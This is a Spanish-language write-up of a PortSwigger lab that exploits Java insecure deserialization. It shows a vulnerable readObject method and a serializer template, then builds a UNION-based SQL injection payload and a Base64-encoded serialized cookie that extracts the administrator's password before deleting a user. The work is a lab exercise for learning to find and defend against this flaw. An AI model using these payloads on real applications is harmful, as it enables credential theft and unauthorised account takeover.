
---
title: "PortSwigger Lab: Developing a Custom Gadget Chain for Java Deserialization"
date: 2026-12-20 18:00:00 +0100
categories: [Laboratorio]
tags: [java, web]
---

# PortSwigger Lab: Developing a Custom Gadget Chain for Java Deserialization

> **Categoría:** Insecure Deserialization  
> **Dificultad:** Expert  
> **Vulnerabilidad:** Java Object Injection / Custom Gadget Chain / SQLInjection
> **Herramientas:** Burp Suite, CyberChef

## Objetivo

El objetivo del laboratorio consiste en desarrollar una cadena de gadgets personalizada en Java para explotar un proceso de deserialización inseguro, encontrar la contraseña del administrador de la web y borrar el usuario `Carlos`.

Para construir la cadena fue necesario analizar cómo interactúan las distintas clases y métodos entre sí, con el objetivo de identificar una secuencia de llamadas que nos permita controlar el flujo de ejecución durante la deserialización.

## Identificación

Nos loggeamos con el usuario `wiener` y la contraseña `peter` que nos da el laboratorio.  Dentro de `Target`, revisamos los archivos del servidor web y vemos que hay uno llamado `AccessToken.java` dentro de una carpeta llamada `backup`. 
![Ficheros del Target](/assets/img/gadget-java/target.PNG)

Mandamos la petición interceptada al Repeater, y revisamos el código de `AccessToken.java`. Se trata de un código que serializa un usuario. Buscamos dentro de `backup` algún archivo más, y nos encontramos con otro llamado `ProductTemplate.java`, el cual parece serializar objetos `ProductTemplate`. 
![Árbol de ficheros](/assets/img/gadget-java/repeater.PNG)
## Análisis

La clase ProductTemplate es la siguiente:
```java
package data.productcatalog;
import common.db.JdbcConnectionBuilder;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.Serializable;
import java.sql.Connection;
import java.sql.ResultSet;
import java.sql.SQLException;
import java.sql.Statement;

public class ProductTemplate implements Serializable
{
    static final long serialVersionUID = 1L;

    private final String id;
    private transient Product product;

    public ProductTemplate(String id)
    {
        this.id = id;
    }

    private void readObject(ObjectInputStream inputStream) throws IOException, ClassNotFoundException
    {
        inputStream.defaultReadObject();

        JdbcConnectionBuilder connectionBuilder = JdbcConnectionBuilder.from(
                "org.postgresql.Driver",
                "postgresql",
                "localhost",
                5432,
                "postgres",
                "postgres",
                "password"
        ).withAutoCommit();
        try
        {
            Connection connect = connectionBuilder.connect(30);
            String sql = String.format("SELECT * FROM products WHERE id = '%s' LIMIT 1", id);
            Statement statement = connect.createStatement();
            ResultSet resultSet = statement.executeQuery(sql);
            if (!resultSet.next())
            {
                return;
            }
            product = Product.from(resultSet);
        }
        catch (SQLException e)
        {
            throw new IOException(e);
        }
    }
    
    public String getId()
    {
        return id;
    }

    public Product getProduct()
    {
        return product;
    }
}
```
Lo que llama la atención de primeras es la consulta SQL contenida en el string `sql`, la cual introduce el valor que hay dentro de la variable `id`. Como no parece que haya ningún método de sanitización de los datos, podemos probar si la aplicación es vulnerable a SQLInjection, creando nuestro objeto `ProductTemplate` y pasándole una consulta SQL dentro de `id`.

Para comprobarlo, haremos uso de la plantilla que nos proporciona el laboratorio para crear objetos serializados en Java, y la adaptaremos para crear un `ProductTemplate`.

```java
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;
import java.util.Base64;
import data.productcatalog.ProductTemplate;

class Main {
    public static void main(String[] args) throws Exception {
        ProductTemplate originalObject = new ProductTemplate("payload");
        String serializedObject = serialize(originalObject);
        System.out.println("Serialized object: " + serializedObject);
    }

    private static String serialize(Serializable obj) throws Exception {
        ByteArrayOutputStream baos = new ByteArrayOutputStream(512);
        try (ObjectOutputStream out = new ObjectOutputStream(baos)) {
            out.writeObject(obj);
        }
        return Base64.getEncoder().encodeToString(baos.toByteArray());
    }
}
```
Probamos con un payload simple:
```text
'UNION SELECT NULL, NULL --
```
Codificamos los caracteres especiales a URL, y cambiamos nuestra cookie de usuario por el payload a través del navegador:
![](/assets/img/gadget-java/union.PNG)

## Explotación
Como hemos visto que la aplicación es vulnerable a SQL Injection mediante un objeto serializado, primero necesitaremos encontrar el número de columnas que tiene la consulta. Probamos a hacer `UNION` con varios `NULL`, hasta que el error cambie. Cuando insertamos ocho `NULL`:
![Cast Exception](/assets/img/gadget-java/cast-exception.PNG)

Ahora solo falta comprobar cuál es la columna que nos devolverá la contraseña. Probamos a cambiar cada `NULL` por un string. Las columnas 4, 5 y 7 son numéricas y devuelven el string marcado como un error, pero si ponemos `password` no nos devuelve nada. Probamos a hacer un cast en una de ellas:
```text
rO0ABXNyACNkYXRhLnByb2R1Y3RjYXRhbG9nLlByb2R1Y3RUZW1wbGF0ZQAAAAAAAAABAgABTAACaWR0ABJMamF2YS9sYW5nL1N0cmluZzt4cHQAXidVTklPTiBTRUxFQ1QgTlVMTCwgTlVMTCwgTlVMTCwgQ0FTVChwYXNzd29yZCBBUyBudW1lcmljKSwgTlVMTCwgTlVMTCwgTlVMTCwgTlVMTCBGUk9NIFVTRVJTLS0%3D
```
![Contraseña del administrador](/assets/img/gadget-java/password.PNG)

Nos loggeamos siendo administrador, y borramos el usuario:
![Laboratorio resuelto](/assets/img/gadget-java/solved.PNG)

## Conclusiones

En este laboratorio hemos comprobado cómo la serialización y deserialización de objetos Java puede utilizarse como vía de entrada para una SQL Injection. Aunque el objeto se encontraba correctamente serializado, el problema aparecía durante su deserialización, ya que el método `readObject()` utilizaba directamente el valor del atributo `id` para construir una consulta SQL.

Esto demuestra que no basta con controlar la forma en la que se serializan los objetos, sino que también es necesario revisar qué operaciones se realizan automáticamente al deserializarlos y cómo se procesan los datos contenidos en ellos.

En este caso, la falta de validación del atributo `id` permitió manipular la consulta SQL mediante el objeto serializado y extraer información sensible de la base de datos, como la contraseña del administrador. Por tanto, una deserialización insegura puede facilitar la explotación de otras vulnerabilidades presentes en la aplicación, incluso cuando estas no están directamente relacionadas con la serialización.
